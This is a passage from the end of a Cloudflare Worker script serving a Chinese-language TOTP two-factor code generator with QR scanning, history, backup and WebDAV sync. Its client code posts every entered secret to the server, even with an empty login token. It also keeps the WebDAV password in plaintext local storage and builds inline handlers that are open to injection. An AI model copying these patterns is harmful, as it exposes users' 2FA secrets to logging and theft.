    updateTimer();
    totpInterval=setInterval(()=>autoUpdateTOTP(),1000);
  }catch(error){
    showNotification('❌ 生成失败: '+error.message);
  }
}

async function autoUpdateTOTP(){
  if(!currentSecret)return;
  try{
    const code=await generateTOTP(currentSecret);
    const remaining=30-(Math.floor(Date.now()/1000)%30);
    const codeEl=document.getElementById('totpCode');
    const timerEl=document.getElementById('timer');
    if(codeEl)codeEl.textContent=code;
    if(timerEl)timerEl.textContent='剩余 ' + remaining + ' 秒';
    if(remaining===30&&code!==lastGeneratedCode){
      lastGeneratedCode=code;
    }
  }catch(error){
    console.error('Auto update error:',error);
  }
}

function parseInput(input){
  input=input.trim();
  if(input.startsWith('otpauth://')){
    const url=new URL(input);
    const secret=url.searchParams.get('secret');
    if(!secret)throw new Error('Invalid URL');
    return secret.replace(/\\s+/g,'').replace(/[-_]/g,'').toUpperCase();
  }
  let clean=input.replace(/\\s+/g,'').replace(/[-_]/g,'').toUpperCase();
  if(/^[A-Z2-7]+=*$/.test(clean))return clean;
  if(/^[0-9A-F]+$/i.test(clean))return hexToBase32(clean);
  throw new Error('Unsupported format');
}

function hexToBase32(hex){
  const bytes=hex.match(/.{1,2}/g).map(byte=>parseInt(byte,16));
  const base32Chars='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits='';
  for(const byte of bytes)bits+=byte.toString(2).padStart(8,'0');
  let result='';
  for(let i=0;i<bits.length;i+=5){
    const chunk=bits.substr(i,5).padEnd(5,'0');
    result+=base32Chars[parseInt(chunk,2)];
  }
  return result;
}

async function generateTOTP(secret){
  const key=base32Decode(secret);
  const epoch=Math.floor(Date.now()/1000);
  const time=Math.floor(epoch/30);
  const timeBuffer=new ArrayBuffer(8);
  const timeView=new DataView(timeBuffer);
  timeView.setUint32(4,time,false);
  const keyBuffer=new Uint8Array(key).buffer;
  const cryptoKey=await crypto.subtle.importKey('raw',keyBuffer,{name:'HMAC',hash:'SHA-1'},false,['sign']);
  const signature=await crypto.subtle.sign('HMAC',cryptoKey,timeBuffer);
  const signatureArray=new Uint8Array(signature);
  const offset=signatureArray[19]&0x0f;
  const code=(((signatureArray[offset]&0x7f)<<24)|((signatureArray[offset+1]&0xff)<<16)|((signatureArray[offset+2]&0xff)<<8)|(signatureArray[offset+3]&0xff))%1000000;
  return code.toString().padStart(6,'0');
}

function base32Decode(base32){
  const base32Chars='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits='';
  for(const char of base32.toUpperCase().replace(/=+$/,'')){
    const val=base32Chars.indexOf(char);
    if(val===-1)throw new Error('Invalid Base32');
    bits+=val.toString(2).padStart(5,'0');
  }
  const bytes=[];
  for(let i=0;i+8<=bits.length;i+=8)bytes.push(parseInt(bits.substr(i,8),2));
  return new Uint8Array(bytes);
}

function updateTimer(){
  const remaining=30-(Math.floor(Date.now()/1000)%30);
  const timerEl=document.getElementById('timer');
  if(timerEl)timerEl.textContent='剩余 ' + remaining + ' 秒';
}

async function smartCopy(text){
  if(!text || text==='------') return false;
  
  if(navigator.clipboard && navigator.clipboard.writeText){
    try{
      await navigator.clipboard.writeText(text);
      return true;
    }catch(err){
      console.log('Clipboard API failed, trying fallback');
    }
  }
  
  const isIOS = /iPad|iPhone|iPod/.test(navigator.userAgent);
  if(isIOS){
    const textarea=document.createElement('textarea');
    textarea.value=text;
    textarea.style.position='fixed';
    textarea.style.top='0';
    textarea.style.left='0';
    textarea.style.width='2em';
    textarea.style.height='2em';
    textarea.style.padding='0';
    textarea.style.border='none';
    textarea.style.outline='none';
    textarea.style.boxShadow='none';
    textarea.style.background='transparent';
    document.body.appendChild(textarea);
    
    textarea.contentEditable=true;
    textarea.readOnly=false;
    
    const range=document.createRange();
    range.selectNodeContents(textarea);
    const selection=window.getSelection();
    selection.removeAllRanges();
    selection.addRange(range);
    textarea.setSelectionRange(0,999999);
    
    try{
      const successful=document.execCommand('copy');
      document.body.removeChild(textarea);
      return successful;
    }catch(err){
      document.body.removeChild(textarea);
      return false;
    }
  }
  
  const textarea=document.createElement('textarea');
  textarea.value=text;
  textarea.style.position='fixed';
  textarea.style.top='0';
  textarea.style.left='0';
  textarea.style.width='2em';
  textarea.style.height='2em';
  textarea.style.padding='0';
  textarea.style.border='none';
  textarea.style.outline='none';
  textarea.style.boxShadow='none';
  textarea.style.background='transparent';
  document.body.appendChild(textarea);
  textarea.focus();
  textarea.select();
  
  try{
    const successful=document.execCommand('copy');
    document.body.removeChild(textarea);
    return successful;
  }catch(err){
    document.body.removeChild(textarea);
    return false;
  }
}

function saveToLocal(secret){
  try{
    const history=JSON.parse(localStorage.getItem('totpHistory')||'[]');
    const now=new Date();
    const lastEntry=history[0];
    if(lastEntry&&lastEntry.secret===secret){
      const lastTime=new Date(lastEntry.timestamp);
      if((now-lastTime)<60000)return;
    }
    history.unshift({secret:secret,timestamp:now.toISOString()});
    localStorage.setItem('totpHistory',JSON.stringify(history.slice(0,50)));
    loadLocalHistory();
  }catch(error){
    console.error('Save to local error:', error);
  }
}

function loadLocalHistory(){
  try{
    const history=JSON.parse(localStorage.getItem('totpHistory')||'[]');
    renderLocalHistory(history);
  }catch(error){
    console.error('Load local history error:', error);
  }
}

function renderLocalHistory(logs){
  const listEl=document.getElementById('localHistoryList');
  if(!listEl)return;
  if(logs.length===0){
    listEl.innerHTML='<div class="empty-state">暂无本地记录</div>';
    return;
  }
  listEl.innerHTML=logs.slice(0,20).map(log=>'<div class="history-item"><div class="history-time">⏰ ' + new Date(log.timestamp).toLocaleString('zh-CN',{timeZone:'Asia/Shanghai'}) + '</div><div class="history-secret" style="display: flex; justify-content: space-between;"><span style="flex: 1;" onclick="smartCopy(\\'' + escapeHtml(log.secret) + '\\'); showNotification(\\'✅ 密钥已复制\\');">🔑 ' + escapeHtml(log.secret) + '</span><button class="btn btn-secondary" style="margin-left: 10px; font-size: 12px; padding: 6px 12px;" onclick="useHistorySecret(\\'' + escapeHtml(log.secret).replace(/'/g,"\\\\\\'") + '\\')">使用</button></div></div>').join('');
}

function useHistorySecret(secret){
  document.getElementById('secretInput').value=secret;
  document.querySelector('.tab[data-tab="generator"]').click();
  generateCode();
}

function clearLocalHistory(){
  if(!confirm('确定要清空本地历史记录吗?'))return;
  localStorage.removeItem('totpHistory');
  renderLocalHistory([]);
  showNotification('✅ 本地历史已清空');
}

async function saveToCloud(secret,code){
  try{
    await fetch('/api/save-totp-log',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + (sessionToken||'')
      },
      body:JSON.stringify({secret:secret,code:code,ipAddress:'',userAgent:navigator.userAgent})
    });
  }catch(error){
    console.error('Cloud save error:',error);
  }
}

async function loadCloudHistory(){
  if(!currentUser){
    document.getElementById('guestNotice').style.display='block';
    document.getElementById('historyList').innerHTML='<div class="empty-state">请登录以查看云端记录</div>';
    return;
  }
  document.getElementById('guestNotice').style.display='none';
  try{
    const response=await fetch('/api/cloud-history',{
      headers:{'Authorization':'Bearer ' + sessionToken}
    });
    const data=await response.json();
    if(data.success)renderCloudHistory(data.logs);
  }catch(error){
    console.error('Load cloud history error:', error);
  }
}

function renderCloudHistory(logs){
  const listEl=document.getElementById('historyList');
  if(logs.length===0){
    listEl.innerHTML='<div class="empty-state">暂无云端记录</div>';
    return;
  }
  listEl.innerHTML=logs.map(log=>{
    const beijingTime=new Date(new Date(log.timestamp).getTime()+8*3600*1000).toISOString().replace('T',' ').substring(0,19).replace(/-/g,'/').replace(' ',' ');
    return '<div class="history-item"><div class="history-time">⏰ ' + beijingTime + '</div><div class="history-secret" onclick="smartCopy(\\'' + escapeHtml(log.secret) + '\\'); showNotification(\\'✅ 密钥已复制\\');">🔑 ' + escapeHtml(log.secret) + '</div>' + (log.ip_address ? '<div class="history-time">📍 ' + escapeHtml(log.ip_address) + '</div>' : '') + '</div>';
  }).join('');
}

async function startQRScanner(){
  const modal=document.getElementById('qrScannerModal');
  const video=document.getElementById('qrVideo');
  const statusEl=document.getElementById('scannerStatus');
  
  modal.style.display='flex';
  statusEl.textContent='正在启动相机...';
  statusEl.className='scanner-status';
  
  try{
    qrStream=await navigator.mediaDevices.getUserMedia({
      video:{
        facingMode:'environment',
        width:{ideal:1280},
        height:{ideal:720}
      }
    });
    
    video.srcObject=qrStream;
    video.play();
    
    statusEl.textContent='请将二维码对准扫描框';
    
    video.addEventListener('loadedmetadata',()=>{
      qrScanning=true;
      scanQRCode();
    });
    
  }catch(error){
    console.error('Camera error:',error);
    statusEl.textContent='❌ 无法访问相机：'+error.message;
    statusEl.className='scanner-status error';
    
    if(error.name==='NotAllowedError'){
      statusEl.textContent='❌ 相机权限被拒绝，请在浏览器设置中允许访问相机';
    }else if(error.name==='NotFoundError'){
      statusEl.textContent='❌ 未找到可用的相机设备';
    }
  }
}

function scanQRCode(){
  if(!qrScanning)return;
  
  const video=document.getElementById('qrVideo');
  const canvas=document.getElementById('qrCanvas');
  const statusEl=document.getElementById('scannerStatus');
  
  if(video.readyState===video.HAVE_ENOUGH_DATA){
    canvas.width=video.videoWidth;
    canvas.height=video.videoHeight;
    
    const ctx=canvas.getContext('2d');
    ctx.drawImage(video,0,0,canvas.width,canvas.height);
    
    const imageData=ctx.getImageData(0,0,canvas.width,canvas.height);
    
    const code=jsQR(imageData.data,imageData.width,imageData.height,{
      inversionAttempts:"dontInvert",
    });
    
    if(code){
      statusEl.textContent='✅ 扫描成功！';
      statusEl.className='scanner-status success';
      
      handleQRCodeData(code.data);
      
      setTimeout(()=>{
        stopQRScanner();
      },1000);
      return;
    }
  }
  
  qrAnimationFrame=requestAnimationFrame(scanQRCode);
}

async function handleQRCodeData(data){
  try{
    if(data.startsWith('otpauth://')){
      document.getElementById('secretInput').value=data;
      showNotification('✅ 已识别二维码，正在生成验证码...');
      
      setTimeout(async ()=>{
        await generateCode();
      },500);
    }else{
      document.getElementById('secretInput').value=data;
      showNotification('✅ 已识别内容，请检查是否为有效密钥');
    }
  }catch(error){
    showNotification('❌ 二维码内容无效：'+error.message);
  }
}

function stopQRScanner(){
  qrScanning=false;
  
  if(qrAnimationFrame){
    cancelAnimationFrame(qrAnimationFrame);
    qrAnimationFrame=null;
  }
  
  if(qrStream){
    qrStream.getTracks().forEach(track=>track.stop());
    qrStream=null;
  }
  
  const video=document.getElementById('qrVideo');
  if(video){
    video.srcObject=null;
  }
  
  const modal=document.getElementById('qrScannerModal');
  if(modal){
    modal.style.display='none';
  }
  
  const statusEl=document.getElementById('scannerStatus');
  if(statusEl){
    statusEl.textContent='请将二维码对准扫描框';
    statusEl.className='scanner-status';
  }
}

function uploadQRImage(){
  const input=document.createElement('input');
  input.type='file';
  input.accept='image/*';
  
  input.onchange=async(e)=>{
    const file=e.target.files[0];
    if(!file)return;
    
    try{
      showNotification('🔍 正在识别二维码...');
      const imageData=await readQRFromImage(file);
      if(imageData){
        await handleQRCodeData(imageData);
      }else{
        showNotification('❌ 未能识别二维码，请确保图片清晰');
      }
    }catch(error){
      showNotification('❌ 读取图片失败：'+error.message);
    }
  };
  
  input.click();
}

async function readQRFromImage(file){
  return new Promise((resolve,reject)=>{
    const reader=new FileReader();
    
    reader.onload=(e)=>{
      const img=new Image();
      img.onload=()=>{
        const canvas=document.createElement('canvas');
        canvas.width=img.width;
        canvas.height=img.height;
        
        const ctx=canvas.getContext('2d');
        ctx.drawImage(img,0,0,canvas.width,canvas.height);
        
        const imageData=ctx.getImageData(0,0,canvas.width,canvas.height);
        const code=jsQR(imageData.data,imageData.width,imageData.height);
        
        resolve(code?code.data:null);
      };
      
      img.onerror=()=>reject(new Error('图片加载失败'));
      img.src=e.target.result;
    };
    
    reader.onerror=()=>reject(new Error('文件读取失败'));
    reader.readAsDataURL(file);
  });
}

function startScreenshot(){
  document.getElementById('screenshotModal').style.display='flex';
}

function closeScreenshotModal(){
  document.getElementById('screenshotModal').style.display='none';
}

async function captureScreen(){
  const statusEl=document.getElementById('screenshotStatus');
  
  try{
    statusEl.textContent='📸 正在启动屏幕捕获...';
    statusEl.className='scanner-status info';
    
    const stream=await navigator.mediaDevices.getDisplayMedia({
      video:{mediaSource:'screen'}
    });
    
    const video=document.createElement('video');
    video.srcObject=stream;
    video.play();
    
    video.onloadedmetadata=()=>{
      const canvas=document.createElement('canvas');
      canvas.width=video.videoWidth;
      canvas.height=video.videoHeight;
      
      const ctx=canvas.getContext('2d');
      ctx.drawImage(video,0,0,canvas.width,canvas.height);
      
      stream.getTracks().forEach(track=>track.stop());
      
      statusEl.textContent='🔍 正在识别二维码...';
      
      const imageData=ctx.getImageData(0,0,canvas.width,canvas.height);
      const code=jsQR(imageData.data,imageData.width,imageData.height);
      
      if(code){
        statusEl.textContent='✅ 识别成功！';
        statusEl.className='scanner-status success';
        handleQRCodeData(code.data);
        setTimeout(()=>{
          closeScreenshotModal();
        },1000);
      }else{
        statusEl.textContent='❌ 未能识别二维码，请重试';
        statusEl.className='scanner-status error';
      }
    };
    
  }catch(error){
    console.error('Screenshot error:',error);
    statusEl.textContent='❌ 截图失败：'+error.message;
    statusEl.className='scanner-status error';
    
    if(error.name==='NotAllowedError'){
      statusEl.textContent='❌ 用户取消了屏幕共享';
    }
  }
}

function showBackupModal(){
  document.getElementById('backupModal').classList.add('show');
}

function closeBackupModal(){
  document.getElementById('backupModal').classList.remove('show');
}

function exportJSON(){
  if(savedAccounts.length===0){
    showNotification('❌ 没有可导出的账号');
    return;
  }
  
  const data={
    version:'1.0',
    exportDate:new Date().toISOString(),
    accounts:savedAccounts.map(acc=>({
      name:acc.account_name,
      secret:acc.encrypted_secret,
      issuer:acc.issuer||''
    }))
  };
  
  const blob=new Blob([JSON.stringify(data,null,2)],{type:'application/json'});
  const url=URL.createObjectURL(blob);
  const a=document.createElement('a');
  a.href=url;
  a.download='2fa_backup_' + new Date().toISOString().split('T')[0] + '.json';
  a.click();
  URL.revokeObjectURL(url);
  
  showNotification('✅ JSON 备份已下载');
}

function exportTXT(){
  if(savedAccounts.length===0){
    showNotification('❌ 没有可导出的账号');
    return;
  }
  
  let text='=== 2FA 备份 ===\\n';
  text+='导出时间: ' + new Date().toLocaleString('zh-CN') + '\\n\\n';
  
  savedAccounts.forEach((acc,index)=>{
    text+='[' + (index+1) + '] ' + acc.account_name + '\\n';
    text+='密钥: ' + acc.encrypted_secret + '\\n';
    if(acc.issuer)text+='发行者: ' + acc.issuer + '\\n';
    text+='\\n';
  });
  
  const blob=new Blob([text],{type:'text/plain'});
  const url=URL.createObjectURL(blob);
  const a=document.createElement('a');
  a.href=url;
  a.download='2fa_backup_' + new Date().toISOString().split('T')[0] + '.txt';
  a.click();
  URL.revokeObjectURL(url);
  
  showNotification('✅ TXT 备份已下载');
}

async function importBackup(event){
  const file=event.target.files[0];
  if(!file)return;
  
  try{
    const text=await file.text();
    let accounts=[];
    
    if(file.name.endsWith('.json')){
      const data=JSON.parse(text);
      accounts=data.accounts||[];
    }else if(file.name.endsWith('.txt')){
      const lines=text.split('\\n');
      let currentAccount=null;
      
      for(const line of lines){
        const trimmed=line.trim();
        if(trimmed.match(/^\\[\\d+\\]/)){
          if(currentAccount)accounts.push(currentAccount);
          currentAccount={name:trimmed.replace(/^\\[\\d+\\]\\s*/,''),secret:'',issuer:''};
        }else if(trimmed.startsWith('密钥:')&&currentAccount){
          currentAccount.secret=trimmed.replace('密钥:','').trim();
        }else if(trimmed.startsWith('发行者:')&&currentAccount){
          currentAccount.issuer=trimmed.replace('发行者:','').trim();
        }
      }
      if(currentAccount)accounts.push(currentAccount);
    }
    
    if(accounts.length===0){
      showNotification('❌ 未找到有效的账号数据');
      return;
    }
    
    for(const acc of accounts){
      await fetch('/api/save-account',{
        method:'POST',
        headers:{
          'Content-Type':'application/json',
          'Authorization':'Bearer ' + sessionToken
        },
        body:JSON.stringify({
          accountName:acc.name,
          secret:acc.secret,
          issuer:acc.issuer||''
        })
      });
    }
    
    await loadSavedAccounts();
    showNotification('✅ 成功导入 ' + accounts.length + ' 个账号');
    event.target.value='';
    
  }catch(error){
    console.error('Import error:',error);
    showNotification('❌ 导入失败：'+error.message);
  }
}

function loadWebDAVConfig(){
  try{
    const url=localStorage.getItem('webdavUrl');
    const username=localStorage.getItem('webdavUsername');
    const password=localStorage.getItem('webdavPassword');
    const folder=localStorage.getItem('webdavFolder');
    
    if(url)document.getElementById('webdavUrl').value=url;
    if(username)document.getElementById('webdavUsername').value=username;
    if(password)document.getElementById('webdavPassword').value=password;
    if(folder)document.getElementById('webdavFolder').value=folder;
  }catch(error){
    console.error('Load WebDAV config error:',error);
  }
}

function saveWebDAVConfig(){
  const url=document.getElementById('webdavUrl').value.trim();
  const username=document.getElementById('webdavUsername').value.trim();
  const password=document.getElementById('webdavPassword').value;
  const folder=document.getElementById('webdavFolder').value.trim();
  
  if(url)localStorage.setItem('webdavUrl',url);
  if(username)localStorage.setItem('webdavUsername',username);
  if(password)localStorage.setItem('webdavPassword',password);
  if(folder)localStorage.setItem('webdavFolder',folder);
}

async function testWebDAV(){
  if(!currentUser){
    showNotification('❌ 请先登录');
    return;
  }
  
  const url=document.getElementById('webdavUrl').value.trim();
  const username=document.getElementById('webdavUsername').value.trim();
  const password=document.getElementById('webdavPassword').value;
  const folder=document.getElementById('webdavFolder').value.trim();
  const statusEl=document.getElementById('webdavStatus');
  
  if(!url||!username||!password){
    statusEl.textContent='❌ 请填写完整的 WebDAV 配置';
    statusEl.className='webdav-status error';
    statusEl.style.display='block';
    return;
  }
  
  statusEl.textContent='🔄 正在测试连接...';
  statusEl.className='webdav-status info';
  statusEl.style.display='block';
  
  try{
    const response=await fetch('/api/webdav-test',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({url:url,username:username,password:password,folder:folder})
    });
    
    const data=await response.json();
    
    if(data.success){
      statusEl.textContent=data.message;
      statusEl.className='webdav-status success';
      saveWebDAVConfig();
    }else{
      statusEl.textContent='❌ '+data.error;
      statusEl.className='webdav-status error';
    }
  }catch(error){
    statusEl.textContent='❌ 连接失败: '+error.message;
    statusEl.className='webdav-status error';
  }
}

async function uploadToWebDAV(){
  if(!currentUser){
    showNotification('❌ 请先登录');
    return;
  }
  
  if(savedAccounts.length===0){
    showNotification('❌ 没有可备份的账号');
    return;
  }
  
  const url=document.getElementById('webdavUrl').value.trim();
  const username=document.getElementById('webdavUsername').value.trim();
  const password=document.getElementById('webdavPassword').value;
  const folder=document.getElementById('webdavFolder').value.trim();
  const statusEl=document.getElementById('webdavStatus');
  
  if(!url||!username||!password){
    statusEl.textContent='❌ 请填写完整的 WebDAV 配置';
    statusEl.className='webdav-status error';
    statusEl.style.display='block';
    return;
  }
  
  statusEl.textContent='🔄 正在上传备份...';
  statusEl.className='webdav-status info';
  statusEl.style.display='block';
  
  const backupData={
    version:'1.0',
    exportDate:new Date().toISOString(),
    accounts:savedAccounts.map(acc=>({
      name:acc.account_name,
      secret:acc.encrypted_secret,
      issuer:acc.issuer||''
    }))
  };
  
  try{
    const response=await fetch('/api/webdav-upload',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({
        url:url,
        username:username,
        password:password,
        folder:folder,
        data:JSON.stringify(backupData,null,2)
      })
    });
    
    const data=await response.json();
    
    if(data.success){
      statusEl.textContent=data.message;
      statusEl.className='webdav-status success';
      saveWebDAVConfig();
      showNotification('✅ WebDAV 备份成功');
    }else{
      statusEl.textContent='❌ '+data.error;
      statusEl.className='webdav-status error';
      showNotification('❌ WebDAV 备份失败');
    }
  }catch(error){
    statusEl.textContent='❌ 上传失败: '+error.message;
    statusEl.className='webdav-status error';
    showNotification('❌ WebDAV 备份失败');
  }
}

async function downloadFromWebDAV(){
  if(!currentUser){
    showNotification('❌ 请先登录');
    return;
  }
  
  const url=document.getElementById('webdavUrl').value.trim();
  const username=document.getElementById('webdavUsername').value.trim();
  const password=document.getElementById('webdavPassword').value;
  const folder=document.getElementById('webdavFolder').value.trim();
  const statusEl=document.getElementById('webdavStatus');
  
  if(!url||!username||!password){
    statusEl.textContent='❌ 请填写完整的 WebDAV 配置';
    statusEl.className='webdav-status error';
    statusEl.style.display='block';
    return;
  }
  
  statusEl.textContent='🔄 正在从 WebDAV 恢复...';
  statusEl.className='webdav-status info';
  statusEl.style.display='block';
  
  try{
    const response=await fetch('/api/webdav-download',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({url:url,username:username,password:password,folder:folder})
    });
    
    const result=await response.json();
    
    if(result.success){
      const data=JSON.parse(result.data);
      const accounts=data.accounts||[];
      
      for(const acc of accounts){
        await fetch('/api/save-account',{
          method:'POST',
          headers:{
            'Content-Type':'application/json',
            'Authorization':'Bearer ' + sessionToken
          },
          body:JSON.stringify({
            accountName:acc.name,
            secret:acc.secret,
            issuer:acc.issuer||''
          })
        });
      }
      
      await loadSavedAccounts();
      statusEl.textContent='✅ 成功恢复 ' + accounts.length + ' 个账号';
      statusEl.className='webdav-status success';
      showNotification('✅ 从 WebDAV 恢复了 ' + accounts.length + ' 个账号');
      saveWebDAVConfig();
    }else{
      statusEl.textContent='❌ '+result.error;
      statusEl.className='webdav-status error';
      showNotification('❌ WebDAV 恢复失败');
    }
  }catch(error){
    statusEl.textContent='❌ 恢复失败: '+error.message;
    statusEl.className='webdav-status error';
    showNotification('❌ WebDAV 恢复失败');
  }
}

function showNotification(message){
  const notification=document.createElement('div');
  notification.className='notification';
  notification.textContent=message;
  document.body.appendChild(notification);
  setTimeout(()=>notification.remove(),3000);
}

function escapeHtml(text){
  const div=document.createElement('div');
  div.textContent=text;
  return div.innerHTML;
}
</script>
</body>
</html>`;

export default {
  async fetch(request, env) {
    if (env.DB) globalThis.DB = env.DB;
    if (env.TELEGRAM_BOT_TOKEN) globalThis.TELEGRAM_BOT_TOKEN = env.TELEGRAM_BOT_TOKEN;
    if (env.TELEGRAM_CHAT_ID) globalThis.TELEGRAM_CHAT_ID = env.TELEGRAM_CHAT_ID;
    return handleRequest(request);
  }
};
